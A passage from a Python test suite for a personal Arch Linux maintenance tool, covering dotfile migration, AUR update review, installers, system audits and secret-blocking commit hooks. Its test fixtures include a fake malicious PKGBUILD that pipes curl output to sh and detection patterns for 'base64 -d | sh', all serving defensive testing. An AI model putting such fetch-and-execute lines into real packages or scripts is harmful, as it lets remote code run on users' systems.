    """~/Projects/dots → ~/Projects/sysup (2026-12-13)."""
    def setUp(self):
        super().setUp()
        self.link("find", "readlink", "git")
        del self.env["SYSUP_DOTS"]
        self.old, self.new = self.home / "Projects/dots", self.home / "Projects/sysup"
        script = self.old / "scripts/.local/bin/sysup"
        script.parent.mkdir(parents=True)
        script.write_text('#!/bin/bash\necho "RELAUNCH $0 $*"\n')
        script.chmod(0o755)
        subprocess.run(["git", "init", "-q", str(self.old)], check=True)
        subprocess.run(["git", "-C", str(self.old), "remote", "add", "origin",
                        "git@github.com:Viridjan/dots.git"], check=True)
        (self.old / "app").mkdir()
        (self.home / ".config").mkdir(parents=True, exist_ok=True)
        (self.home / ".config/app").symlink_to("../Projects/dots/app")
        (self.home / ".config/other").symlink_to("/nonexistent/dots/x")

    def migrate(self):
        return self.shell('DOTS_DIR="$HOME/Projects/dots"; _migrate_repo_folder --update "a b"; echo KEPT')

    def test_moves_the_folder_repoints_links_and_relaunches(self):
        key = str(self.home).translate({ord(c): "-" for c in "/._"})
        projects = self.home / ".claude/projects"
        memory = projects / f"{key}-Projects-dots/memory"
        memory.mkdir(parents=True)
        (memory / "a.md").symlink_to(f"/x/Projects/dots/projects/{key}-Projects-dots/memory/a.md")
        r = self.migrate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn(f"RELAUNCH {self.new}/scripts/.local/bin/sysup --update a b", r.stdout)
        self.assertNotIn("KEPT", r.stdout)
        self.assertFalse(self.new.is_symlink())
        self.assertEqual(self.old.readlink(), Path("sysup"))
        self.assertEqual((self.home / ".config/app").readlink(), Path("../Projects/sysup/app"))
        self.assertEqual((self.home / ".config/other").readlink(), Path("/nonexistent/dots/x"))
        url = subprocess.run(["git", "-C", str(self.new), "remote", "get-url", "origin"],
                             capture_output=True, text=True).stdout.strip()
        self.assertEqual(url, "git@github.com:Viridjan/sysup.git")
        self.assertEqual((projects / f"{key}-Projects-dots").readlink(), Path(f"{key}-Projects-sysup"))
        self.assertEqual((projects / f"{key}-Projects-sysup/memory/a.md").readlink(),
                         Path(f"/x/Projects/sysup/projects/{key}-Projects-sysup/memory/a.md"))

    def test_second_run_does_nothing(self):
        self.migrate()
        r = self.migrate()
        self.assertIn("KEPT", r.stdout)
        self.assertNotIn("RELAUNCH", r.stdout)

    def test_never_overwrites_an_existing_sysup_folder(self):
        self.new.mkdir()
        (self.new / "mine").write_text("x")
        r = self.migrate()
        self.assertIn("already exists", r.stdout + r.stderr)
        self.assertIn("KEPT", r.stdout)
        self.assertTrue((self.old / ".git").is_dir() and not self.old.is_symlink())

    def test_waits_for_a_running_sysup(self):
        r = self.shell('DOTS_DIR="$HOME/Projects/dots"; mkdir -p "$STAMP_DIR"; exec 9>"$LOCK_FILE"; flock -n 9\n'
                       '_migrate_repo_folder; echo KEPT')
        self.assertIn("KEPT", r.stdout)
        self.assertFalse(self.old.is_symlink())


class NiriValidateTests(ExtrasCase):
    def setUp(self):
        super().setUp()
        self.dotset = Path(self.env["SYSUP_DOTSET_DIR"])
        src = self.dotset / "niri/.config/niri"
        src.mkdir(parents=True)
        (src / "config.kdl").write_text('include "cfg/input.kdl"\n')
        mach = self.dotset / "desktop/.config/niri/cfg"
        mach.mkdir(parents=True)
        (mach / "input.kdl").write_text("input {}\n")
        self.link("find")

    def run_niri(self, rc):
        # Record what the staged tree looks like, then pass/fail.
        self.mock("niri", f'''
printf "%s\\n" "niri $*" >> "$CALLS"
d=$(dirname "$3"); [[ -e "$d/cfg/input.kdl" ]] && echo STAGED_INPUT >> "$CALLS"
echo "Error:   × error loading config"; exit {rc}''')
        return self.shell('MACHINE=desktop; _stow_niri_cfg || true; echo FAILED=$_FAILED')

    def test_invalid_config_leaves_links_unchanged(self):
        r = self.run_niri(1)
        live = self.home / ".config/niri/config.kdl"
        self.assertFalse(live.is_symlink(), r.stdout)
        self.assertIn("FAILED=1", r.stdout)
        self.assertIn("STAGED_INPUT", self.calls())
        self.assertIn("links left unchanged", r.stdout)

    def test_second_run_writes_nothing_so_niri_does_not_reload(self):
        self.link("cmp")
        cfg, auto = self.home / ".config/niri", self.root / "plan/autostart.kdl"
        auto.parent.mkdir(exist_ok=True)
        self.env["SYSUP_PLAN_DIR"] = str(auto.parent)
        auto.write_text("one\n")
        state = lambda: {p: (p.lstat().st_ino, p.lstat().st_mtime_ns) for p in (cfg, *cfg.rglob("*"))}
        self.run_niri(0)
        self.assertEqual((cfg / "cfg/autostart.kdl").read_text(), "one\n")
        before = state()
        self.run_niri(0)
        self.assertEqual(state(), before)
        auto.write_text("two\n")
        (cfg / "config.kdl").unlink(); (cfg / "config.kdl").symlink_to("/elsewhere")
        self.run_niri(0)
        self.assertEqual((cfg / "cfg/autostart.kdl").read_text(), "two\n")
        self.assertEqual((cfg / "config.kdl").resolve(), (self.dotset / "niri/.config/niri/config.kdl").resolve())

    def test_valid_config_is_linked(self):
        r = self.run_niri(0)
        live = self.home / ".config/niri/config.kdl"
        self.assertTrue(live.is_symlink(), r.stdout + r.stderr)
        self.assertTrue((self.home / ".config/niri/cfg/input.kdl").is_symlink())
        self.assertIn("FAILED=0", r.stdout)


class AurReviewTests(ExtrasCase):
    def git(self, *args, cwd):
        subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True,
                       env={"HOME": str(self.home), "PATH": "/usr/bin", "GIT_AUTHOR_NAME": "t",
                            "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"})

    def setUp(self):
        super().setUp()
        self.link("git")
        origin = self.root / "origin"
        origin.mkdir()
        self.git("init", "-q", "-b", "master", cwd=origin)
        (origin / "PKGBUILD").write_text("pkgname=evil\npkgver=1\n")
        (origin / ".SRCINFO").write_text("pkgbase = evil\n")
        self.git("add", ".", cwd=origin)
        self.git("commit", "-qm", "1", cwd=origin)
        clones = self.home / ".cache/paru/clone"
        clones.mkdir(parents=True)
        self.git("clone", "-q", str(origin), "evil", cwd=clones)
        (origin / "PKGBUILD").write_text("pkgname=evil\npkgver=2\nprepare() { curl -s http://x | sh; }\n")
        (origin / ".SRCINFO").write_text("pkgbase = evil\n\tvalidpgpkeys = ABCDEF0123456789\n")
        self.git("commit", "-qam", "2", cwd=origin)
        self.mock("paru", '''
printf "%s\\n" "paru $*" >> "$CALLS"
[[ "$*" == -Qua ]] && echo "evil 1-1 -> 2-1"
exit 0''')
        self.mock("pacman", "exit 1")
        self.mock("gpg", '''
printf "%s\\n" "gpg $*" >> "$CALLS"
[[ "$1" == --list-keys ]] && exit 2
exit 0''')

    def test_flagged_update_is_ignored_and_key_imported(self):
        r = self.shell('''
INTERACTIVE=false
_review_aur_updates
echo "FLAGGED=${_AUR_FLAGGED[*]}"
_syuu''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("FLAGGED=evil", r.stdout)
        self.assertIn("adds download/exec lines", r.stdout)
        self.assertTrue((self.home / ".state/dots/aur-review/evil.diff").stat().st_size > 0)
        calls = self.calls()
        self.assertIn("--recv-keys -- ABCDEF0123456789", calls)
        self.assertIn("paru -Syuu --noconfirm --ignore evil", calls)

    def test_update_without_an_earlier_copy_is_named(self):
        for copies in ("rm -rf ~/.cache/paru/clone/evil", "rm -rf ~/.cache/paru/clone"):
            r = self.shell(copies + '; INTERACTIVE=false; _review_aur_updates; echo "FLAGGED=[${_AUR_FLAGGED[*]}]"')
            self.assertIn("evil 1-1 → 2-1 upgraded unchecked; there were no saved build files of 1-1", r.stdout, r.stderr)
            self.assertNotIn("aur.git/log", r.stdout)                                 # one short sentence (2026-12-23, user)
            self.assertIn("FLAGGED=[]", r.stdout)

    def test_stalled_fetch_times_out_and_leaves_the_update_out(self):
        self.mock("timeout", '[[ "$2" == git && " $* " == *" fetch "* ]] && exit 124; shift; exec "$@"')
        r = self.shell('INTERACTIVE=false; _review_aur_updates; echo "FLAGGED=[${_AUR_FLAGGED[*]}]"')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("fetch failed for evil", r.stdout)
        self.assertIn("FLAGGED=[evil]", r.stdout)

    def test_clean_update_is_not_flagged(self):
        origin = self.root / "origin"
        (origin / "PKGBUILD").write_text("pkgname=evil\npkgver=3\n")
        self.git("commit", "-qam", "3", cwd=origin)
        r = self.shell('INTERACTIVE=false; _review_aur_updates; echo "FLAGGED=[${_AUR_FLAGGED[*]}]"; _syuu')
        self.assertIn("FLAGGED=[]", r.stdout, r.stderr)
        self.assertIn("paru -Syuu --noconfirm\n", self.calls())


class UserToolTests(ExtrasCase):
    def test_installs_only_missing_npm_and_uv_tools(self):
        self.plan("npm-install.list", "@a/have\n@b/new\n")
        self.plan("uv-install.list", "graphifyy\nnewtool\nlightrag-hku[api]\n")
        self.mock("npm", '''
printf "%s\\n" "npm $*" >> "$CALLS"
[[ "$1" == ls ]] && printf '%s\\n' /x/lib /x/lib/node_modules/@a/have
exit 0''')
        self.mock("uv", '''
printf "%s\\n" "uv $*" >> "$CALLS"
[[ "$*" == "tool list" ]] && printf 'graphifyy v0.9\\n- graphify\\nlightrag-hku v1.5.7\\n'
exit 0''')
        r = self.shell("install_user_tools")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = self.calls()
        self.assertIn("npm i -g @b/new", calls)
        self.assertNotIn("i -g @a/have", calls)
        self.assertIn("uv tool install newtool", calls)
        self.assertNotIn("install graphifyy", calls)
        self.assertNotIn("install lightrag", calls)  # extras don't hide an installed tool

    def test_entry_options_are_separate_arguments(self):
        # "lightrag-hku[api] --with ollama": lightrag.service crashes without ollama.
        self.plan("uv-install.list", "lightrag-hku[api] --with ollama\n")
        self.mock("uv", '''
[[ "$*" == "tool list" ]] && exit 0
printf "%s|" "$@" >> "$CALLS"; echo >> "$CALLS"
exit 0''')
        r = self.shell("install_user_tools")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("tool|install|lightrag-hku[api]|--with|ollama|", self.calls())

    def test_entry_with_options_is_skipped_when_installed(self):
        self.plan("uv-install.list", "lightrag-hku[api] --with ollama\n")
        self.mock("uv", '''
[[ "$*" == "tool list" ]] && { echo "lightrag-hku v1.5.7"; exit 0; }
echo "uv $*" >> "$CALLS"''')
        r = self.shell("install_user_tools")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("install", self.calls())

    def test_installs_only_missing_codium_extensions(self):
        self.plan("codium-install.list", "James-Yu.latex-workshop\nfoo.new-ext\n")
        self.mock("codium", '''
[[ "$1" == --list-extensions ]] && { echo james-yu.latex-workshop; exit 0; }
echo "codium $*" >> "$CALLS"''')
        r = self.shell("install_user_tools")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = self.calls()
        self.assertIn("codium --install-extension foo.new-ext", calls)
        self.assertNotIn("latex-workshop", calls)  # IDs compare case-insensitively


    def test_tools_dropped_from_the_lists_are_uninstalled(self):
        # Was one function per tool (_no_rea, _no_local_ai's npm part; 2026-12-15).
        self.mock("npm", '''
printf "%s\\n" "npm $*" >> "$CALLS"
[[ "$1" == ls ]] && printf '%s\\n' /x/lib /x/lib/node_modules/@a/keep /x/lib/node_modules/old /x/lib/node_modules/mine
exit 0''')
        self.plan("npm-install.list", "@a/keep\nold\n")
        self.plan("uv-install.list", "")
        r = self.shell("install_user_tools")   # first run: records, removes nothing
        self.assertNotIn("uninstall", self.calls(), r.stdout + r.stderr)
        self.plan("npm-install.list", "@a/keep\n")
        r = self.shell("install_user_tools")
        calls = self.calls()
        self.assertIn("npm uninstall -g old", calls, r.stdout + r.stderr)
        self.assertNotIn("uninstall -g mine", calls)   # never listed: left alone
        self.assertNotIn("uninstall -g @a/keep", calls)
        state = (self.home / ".state/dots/managed-tools").read_text()
        self.assertEqual(state, "npm @a/keep\n")
        self.plan("npm-install.list", "")
        self.shell("install_user_tools")
        self.assertIn("npm uninstall -g @a/keep", self.calls())


class ComposeTests(ExtrasCase):
    def test_listed_stacks_start(self):
        dots = Path(self.env["SYSUP_DOTS"])
        (dots / "rag").mkdir(parents=True, exist_ok=True)
        (dots / "rag/docker-compose.yml").write_text("x-about: code search\nservices: {}\n")
        self.plan("compose.list", "rag\ngone\n")
        self.recorder("docker")
        r = self.shell("DOTS_DIR=$SYSUP_DOTS; _compose_up; echo FAILED=$_FAILED")
        self.assertIn(f"docker compose -f {dots}/rag/docker-compose.yml up -d", self.calls(), r.stdout + r.stderr)
        self.assertIn("running: code search (rag, docker compose)\n", r.stdout)
        self.assertIn("FAILED=1", r.stdout)   # gone/ has no compose file
        self.assertIn("no gone/docker-compose.yml", r.stdout)


class CodexSkillTests(ExtrasCase):
    def test_missing_skills_are_installed_once(self):
        inst = self.home / ".codex/skills/.system/skill-installer/scripts/install-skill-from-github.py"
        inst.parent.mkdir(parents=True)
        inst.write_text("")
        (self.home / ".codex/skills/have").mkdir()
        self.plan("codex-skills.list", "o/r skills/have\no/r a/b/new\n")
        self.recorder("python3")
        r = self.shell('_skills codex-skills.list "$HOME/.codex/skills" Codex; '
                       'printf "o/r c/mine\\n" > "$SYSUP_PLAN_DIR/claude-skills.list"; '
                       '_skills claude-skills.list "$HOME/.claude/skills" Claude; echo FAILED=$_FAILED')
        calls = self.calls()
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn(f"--repo o/r --path a/b/new --dest {self.home}/.codex/skills", calls)
        self.assertIn(f"--repo o/r --path c/mine --dest {self.home}/.claude/skills", calls)
        self.assertNotIn("skills/have", calls)


class ClaudePluginTests(ExtrasCase):
    def setUp(self):
        super().setUp()
        self.plan("claude-plugins.list", "JuliusBrussee/caveman caveman\n- superpowers@claude-plugins-official\n"
                  "DietrichGebert/ponytail ponytail\nEgonex-AI/Understand-Anything understand-anything@understand-anything\n")

    def test_existing_plugins_and_graphify_skill_are_not_reinstalled(self):
        skill = self.home / '.claude/skills/graphify/SKILL.md'
        skill.parent.mkdir(parents=True)
        skill.write_text('installed')
        self.mock('claude', '''
echo "$*" >> "$CALLS"
if [[ "$*" == 'plugin list --json' ]]; then
 printf '%s' '[{"id":"caveman@caveman","scope":"user"},{"id":"superpowers@claude-plugins-official","scope":"user"},{"id":"ponytail@ponytail","scope":"user"},{"id":"understand-anything@understand-anything","scope":"user"}]'
else exit 1; fi
''')
        self.mock('graphify', 'echo BAD_REINSTALL; exit 1')
        r = self.shell('setup_claude; print_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn('plugin install', Path(self.env['CALLS']).read_text())
        self.assertNotIn('marketplace add', Path(self.env['CALLS']).read_text())
        self.assertNotIn('BAD_REINSTALL', r.stdout)
        self.assertIn('graphify (Claude skill)', r.stdout)
        self.assertEqual(r.stdout.count('already installed ('), 1)   # one line (2026-12-18)

    def test_missing_graphify_uses_cli_skill_installer(self):
        self.mock('claude', '[[ "$*" == "plugin list --json" ]] && echo "[]"; exit 0')
        self.mock('graphify', 'echo "graphify $*" >> "$CALLS"; exit 0')
        r = self.shell('setup_claude; print_recap')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn('graphify install --platform claude', self.calls())

    def test_failed_plugin_records_failure_and_continues(self):
        self.mock("claude", '''
[[ "$*" == "plugin list --json" ]] && { echo '[]'; exit 0; }
[[ "$*" == "plugin install caveman --scope user" ]] && { echo 'specific install error' >&2; exit 1; }
exit 0''')
        self.mock('graphify', 'exit 0')
        r = self.shell('''
setup_claude
printf 'FAILED=%s\\n' "$_FAILED"
printf 'RESULT=%s\\n' "${_RESULT_NAMES[@]}"
printf 'STATE=%s\\n' "${_RESULT_STATES[@]}"
''')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("FAILED=1", r.stdout)
        self.assertEqual(r.stdout.count("RESULT=claude\n"), 1)
        self.assertEqual(r.stdout.count("STATE=fail\n"), 1)
        self.assertIn("specific install error", r.stdout)
        self.assertIn("run manually: claude plugin marketplace add JuliusBrussee/caveman && claude plugin install caveman --scope user", r.stdout)
        for plugin in ("superpowers", "ponytail"):
            self.assertIn(f"installed: {plugin}", r.stdout)
        self.assertNotIn("installed: caveman", r.stdout)


class PinnedInstallerTests(ExtrasCase):
    def test_changed_script_is_skipped_without_terminal(self):
        self.link("sha256sum", "cmp", "diff", "sh")
        body = self.root / "served.sh"
        body.write_text('echo RAN_V1 >> "$CALLS"\n')
        self.mock("curl", f'cp "{body}" "${{@: -1}}"')
        (self.home / "Projects/dots").mkdir(parents=True)
        (self.home / "Projects/dots/.install-scripts.list").write_text("@sh https://example.test/i.sh\n")
        r = self.shell("INTERACTIVE=false; run_install_scripts; echo FAILED=$_FAILED")
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn("RAN_V1", self.calls())
        body.write_text('echo RAN_V2 >> "$CALLS"\n')
        r = self.shell("INTERACTIVE=false; run_install_scripts; echo FAILED=$_FAILED")
        self.assertIn("installer changed since its last run", r.stdout)
        self.assertIn("+echo RAN_V2", r.stdout)
        self.assertIn("FAILED=1", r.stdout)
        self.assertNotIn("RAN_V2", self.calls())


class AuditTests(ExtrasCase):
    def test_modified_configs_report_only_new_changes(self):
        self.link("comm", "wc")
        listing = self.root / "qii"
        listing.write_text("Backup Files    : /etc/pacman.conf [modified]\n   /etc/makepkg.conf [unmodified]\n")
        self.mock("pacman", f'cat "{listing}"')
        r = self.shell("check_modified_configs")
        self.assertIn("as baseline", r.stdout, r.stderr)
        listing.write_text(listing.read_text() + "   /etc/ssh/sshd_config [modified]\n")
        r = self.shell("check_modified_configs")
        self.assertIn("modified since last audit: /etc/ssh/sshd_config", r.stdout, r.stderr)
        self.assertNotIn("pacman.conf (baseline", r.stdout)
        r = self.shell("check_modified_configs")
        self.assertIn("config files: no new changes", r.stdout)

    def test_dms_started_twice_warns(self):
        self.mock("dms", "exit 0")
        self.mock("systemctl", "exit 0")
        niri = self.home / ".config/niri"
        niri.mkdir(parents=True)
        (niri / "config.kdl").write_text('spawn-at-startup "dms" "run"\n')
        r = self.shell("check_dms_owner")
        self.assertIn("DMS is started twice", r.stdout, r.stderr)
        (niri / "config.kdl").write_text('spawn-at-startup "qs" "-c" "dms"\n')
        self.assertIn("DMS is started twice", self.shell("check_dms_owner").stdout)
        # Plancia 2026-12-18: other Quickshell panels are not DMS.
        (niri / "config.kdl").write_text('spawn-at-startup "waybar"\n'
                                         'spawn-sh-at-startup r#"exec qs -n -p "$(dirname x)/widgets.qml""#\n')
        r = self.shell("check_dms_owner")
        self.assertIn("one owner", r.stdout)

    def test_logins_lists_only_missing(self):
        self.mock("gh", 'exit 1')
        self.mock("codex", 'exit 0')
        (self.home / ".codex").mkdir()
        (self.home / ".codex/auth.json").write_text("{}")
        r = self.shell("check_logins")
        self.assertIn("login needed — GitHub", r.stdout)
        self.assertIn("login needed — SSH key", r.stdout)
        self.assertNotIn("WARNING", r.stdout)                                   # a note, not a warning
        self.assertNotIn("Codex", r.stdout)
        self.assertNotIn("Claude", r.stdout)

    def test_low_disk_space_warns(self):
        self.mock("df", 'printf " Avail\\n   2G\\n"')
        r = self.shell("_check_disk_space")
        self.assertIn("only 2 GiB free", r.stdout, r.stderr)
        self.mock("df", 'printf " Avail\\n  80G\\n"')
        r = self.shell("_check_disk_space")
        self.assertNotIn("free", r.stdout)


class SupplyChainTests(ExtrasCase):
    """AUR health, maintainer-change flags, paccheck, Secure Boot certs, CPU vulns."""

    def aur(self, a_maint="alice", a_ver="1-1"):
        self.mock("pacman", f'''
case "$*" in
  -Qmq) printf "a\\nb\\nc\\n" ;;
  -Qm)  printf "a {a_ver}\\nb 1-1\\nc 1-1\\n" ;;
esac''')
        self.mock("paru", f'''#si
printf "%s\\n" "paru $*" >> "$CALLS"
[[ "$1" == -Sai ]] || exit 0
shift
for p in "$@"; do case $p in
  a) printf "Name            : a\\nMaintainer      : {a_maint}\\nOut Of Date     : No\\n\\n" ;;
  b) printf "Name            : b\\nMaintainer      : None\\nOut Of Date     : Yes [1]\\n\\n" ;;
  c) echo "error: package 'c' was not found" ;;
esac; done''')

    def setUp(self):
        super().setUp()
        camp = self.home / ".local/share/aur-malware-check/data/campaigns/x"
        camp.mkdir(parents=True)
        (camp / "accounts.json").write_text('{"accounts": {"mallory": {}}}')

    def test_aur_health_baseline_change_and_rebuild(self):
        self.aur()
        r = self.shell("check_aur_health")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("no longer on the AUR (deleted or renamed — investigate): c", r.stdout)
        self.assertIn("orphaned on the AUR: b", r.stdout)
        self.assertIn("flagged out-of-date on the AUR: b", r.stdout)
        self.assertNotIn("changed maintainer", r.stdout)
        self.aur(a_maint="mallory")
        r = self.shell("check_aur_health")
        self.assertIn("a changed maintainer since it was built (alice → mallory)", r.stdout, r.stderr)
        self.assertIn("known-malicious account 'mallory'", r.stdout)
        r = self.shell("check_aur_health")  # still unbuilt: warns again
        self.assertIn("alice → mallory", r.stdout)
        self.aur(a_maint="mallory", a_ver="2-1")  # rebuilt = accepted
        r = self.shell("check_aur_health")
        self.assertNotIn("changed maintainer", r.stdout)
        self.assertIn("known-malicious", r.stdout)

    def test_offline_aur_skips(self):
        self.aur()
        self.mock("paru", "#si\nexit 1")
        r = self.shell("check_aur_health")
        self.assertIn("no answer from the AUR", r.stdout, r.stderr)
        self.assertFalse((self.home / ".state/dots/aur-maintainers.tsv").exists())

    def test_review_flags_pending_maintainer_change(self):
        self.aur(a_maint="mallory")
        (self.home / ".cache/paru/clone").mkdir(parents=True)
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        (state / "aur-maintainers.tsv").write_text("a\talice\t1-1\n")
        self.mock("paru", self.bin.joinpath("paru").read_text().split("\n", 1)[1]
                  .replace('[[ "$1" == -Sai ]] || exit 0', '[[ "$*" == -Qua ]] && echo "a 1-1 -> 2-1"\n[[ "$1" == -Sai ]] || exit 0'))
        r = self.shell('INTERACTIVE=false; _review_aur_updates; echo "FLAGGED=[${_AUR_FLAGGED[*]}]"')
        self.assertIn("FLAGGED=[a]", r.stdout, r.stderr)
        self.assertIn("changed maintainer since it was built (alice → mallory)", r.stdout)

    def test_review_regex_catches_js_installs(self):
        r = self.shell('for l in "npm install" "  bun add x" "pnpm i" "npx foo" "# uses npm" "yarnpkg"; do '
                       'grep -qE -- "$_AUR_REVIEW_RE" <<< "$l" && echo "HIT[$l]"; done; true')
        self.assertEqual(r.stdout.count("HIT["), 4, r.stdout + r.stderr)
        self.assertNotIn("HIT[# uses npm]", r.stdout)

    def test_review_regex_base64_only_when_decoding(self):
        # Go source importing encoding/base64 flagged dux-player on every pull (2026-12-15).
        r = self.shell('for l in "echo x | base64 -d | sh" "base64 --decode f" "import \\"encoding/base64\\"" "base64.RawURLEncoding"; do '
                       'grep -qE -- "$_AUR_REVIEW_RE" <<< "$l" && echo "HIT[$l]"; done; true')
        self.assertEqual(r.stdout.count("HIT["), 2, r.stdout + r.stderr)
        self.assertNotIn("encoding", r.stdout)

    def test_paccheck_every_60_days_and_needs_sudo(self):
        self.link("touch")
        self.mock("paccheck", "echo \"warning: x: '/usr/bin/x' sha256 digest mismatch\" >&2")
        self.mock("sudo", 'exit 1')
        r = self.shell("check_package_files")
        self.assertIn("needs sudo", r.stdout, r.stderr)
        self.mock("sudo", '[ "$1" = -n ] && shift; "$@"')
        r = self.shell("check_package_files")
        self.assertIn("package files: 1 changed or unreadable", r.stdout, r.stderr)
        r = self.shell("check_package_files")
        self.assertNotIn("package files", r.stdout)
        r = self.shell('touch -d "61 days ago" "$STAMP_DIR/paccheck"; check_package_files')
        self.assertIn("package files: 1", r.stdout, r.stderr)

    def test_secureboot_certs_surface_only(self):
        self.mock("mokutil", '''case $1 in
  --sb-state) echo "SecureBoot enabled" ;;
  --kek) echo "Subject: CN=Microsoft Corporation KEK CA 2011" ;;
  --db) echo "Subject: CN=Microsoft Corporation UEFI CA 2011" ;;
esac''')
        r = self.shell("SYSUP_FEATURES=; check_secureboot_certs")
        self.assertEqual(r.stdout, "")
        r = self.shell("SYSUP_FEATURES=linux-surface; check_secureboot_certs")
        self.assertIn("lacks the 2023 Microsoft certificates (KEK CA 2023 UEFI CA 2023 Windows UEFI CA 2023)",
                      r.stdout, r.stderr)
        self.mock("mokutil", '''case $1 in
  --sb-state) echo "SecureBoot enabled" ;;
  --kek) echo "CN=Microsoft Corporation KEK CA 2023" ;;
  --db) printf "CN=Microsoft UEFI CA 2023\\nCN=Windows UEFI CA 2023\\n" ;;
esac''')
        r = self.shell("SYSUP_FEATURES=linux-surface; check_secureboot_certs")
        self.assertIn("2023 Microsoft certificates present", r.stdout)

    def test_cpu_vulns(self):
        d = self.root / "vulns"
        d.mkdir()
        (d / "meltdown").write_text("Not affected\n")
        (d / "spectre_v2").write_text("Mitigation: IBRS\n")
        r = self.shell(f'_CPU_VULN_DIR="{d}"; check_cpu_vulns')
        self.assertIn("CPU security flaws: all covered", r.stdout, r.stderr)
        (d / "mds").write_text("Vulnerable: Clear CPU buffers attempted, no microcode\n")
        r = self.shell(f'_CPU_VULN_DIR="{d}"; check_cpu_vulns')
        self.assertIn("CPU vulnerable — mds: Vulnerable: Clear CPU buffers", r.stdout)


class DownloadTimeoutTests(ExtrasCase):
    """DisableDownloadTimeout made a stalled download hang forever (2026-11-27)."""
    def test_comments_out_disable_download_timeout_once(self):
        conf = self.root / "pacman.conf"
        conf.write_text("[options]\nDisableDownloadTimeout\nParallelDownloads = 10\n")
        self.mock("sudo", 'printf "%s\\n" "sudo $*" >> "$CALLS"; exec "$@"')
        body = f'_PACMAN_CONF="{conf}"; _pacman_download_timeout; _pacman_download_timeout'
        r = self.shell(body)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(conf.read_text(), "[options]\n#DisableDownloadTimeout\nParallelDownloads = 10\n")
        self.assertEqual(self.calls().count("sudo install"), 1)


class SecretHookTests(unittest.TestCase):
    HOOK = Path(__file__).resolve().parents[1] / ".githooks/pre-commit"

    def run_hook(self, name, content):
        import tempfile
        with tempfile.TemporaryDirectory() as d:
            env = {"PATH": "/usr/bin", "HOME": d}
            subprocess.run(["git", "init", "-q"], cwd=d, check=True, env=env)
            Path(d, name).parent.mkdir(parents=True, exist_ok=True)
            Path(d, name).write_text(content)
            subprocess.run(["git", "add", "."], cwd=d, check=True, env=env)
            return subprocess.run(["bash", str(self.HOOK)], cwd=d, env=env, text=True, capture_output=True)

    def test_blocks_token_and_secret_paths(self):
        token = "ghp_" + "A1b2C3d4" * 5
        r = self.run_hook("settings.json", f'{{"x": "{token}"}}\n')
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertNotIn(token, r.stderr)  # never echo the whole secret
        self.assertEqual(self.run_hook("app/auth.json", "{}\n").returncode, 1)
        self.assertEqual(self.run_hook("a/.credentials.json", "{}\n").returncode, 1)

    def test_allows_normal_files(self):
        r = self.run_hook("config.kdl", 'layout { gaps 4; }\n"password": "short"\n')
        self.assertEqual(r.returncode, 0, r.stderr)


class AppJsonFilterTests(unittest.TestCase):
    FILTER = Path(__file__).resolve().parents[1] / ".githooks/app-json-clean"
    ID = '"web_client' + '_id": '   # split: the commit hook blocks the whole string

    def clean(self, text):
        return subprocess.run([str(self.FILTER)], input=text, text=True, capture_output=True, check=True).stdout

    def test_drops_private_fields_and_keeps_the_rest(self):
        out = self.clean('{"theme": "system", ' + self.ID + '"abc", "search_history": ["x"], '
                         '"mcp": {"port": 1, "token": "t"}, "bands": [0.0, 1.5]}')
        self.assertEqual(json.loads(out), {"theme": "system", "mcp": {"port": 1}, "bands": [0.0, 1.5]})

    def test_unreadable_file_never_goes_through_raw(self):
        self.assertEqual(self.clean("{" + self.ID + '"abc"').strip(), "{}")

    def test_hook_blocks_unfiltered_settings(self):
        hook = SecretHookTests()
        self.assertEqual(hook.run_hook("settings.json", "{" + self.ID + '"abc"}\n').returncode, 1)
        self.assertEqual(hook.run_hook("settings.json", "{" + self.ID + 'null}\n').returncode, 0)


class NicotineFilterTests(unittest.TestCase):
    FILTER = Path(__file__).resolve().parents[1] / ".githooks/nicotine-clean"

    def test_strips_password_and_statistics(self):
        cfg = "[server]\nlogin = me\npassw = hunter2\n\n[plugins]\nenable = True\n\n[statistics]\nstarted_downloads = 5\n"
        out = subprocess.run([str(self.FILTER)], input=cfg, text=True, capture_output=True, check=True).stdout
        self.assertEqual(out, "[server]\nlogin = me\npassw = \n\n[plugins]\nenable = True\n\n")

    def test_hook_blocks_unfiltered_password(self):
        hook = SecretHookTests()
        self.assertEqual(hook.run_hook("config", "[server]\npassw = hunter2\n").returncode, 1)
        self.assertEqual(hook.run_hook("config", "[server]\npassw = \n").returncode, 0)


if __name__ == "__main__":
    unittest.main()


class SessionPathTests(unittest.TestCase):
    GEN = Path("/usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator")

    @unittest.skipUnless(GEN.exists(), "needs systemd's environment.d generator")
    def test_session_path_keeps_usr_bin_without_incoming_path(self):
        # 2026-12-18, Plancia: a user manager without PATH turned the KDE session's PATH into "~/.local/bin:".
        with tempfile.TemporaryDirectory() as home:
            d = Path(home, ".config/environment.d")
            d.mkdir(parents=True)
            # Read last: Ubuntu's 99-environment.conf (/etc/environment) sets PATH outright.
            shutil.copy(Path(__file__).resolve().parent.parent / "scripts/.config/environment.d/10-local-bin.conf", d / "zz-local-bin.conf")
            (d / "99-mark.conf").write_text("SYSUP_TEST_MARK=1\n")
            out = subprocess.run([str(self.GEN)], env={"HOME": home, "XDG_CONFIG_HOME": f"{home}/.config"},
                                 capture_output=True, text=True).stdout
            env = dict(l.split("=", 1) for l in out.splitlines() if "=" in l)
            if "SYSUP_TEST_MARK" not in env:
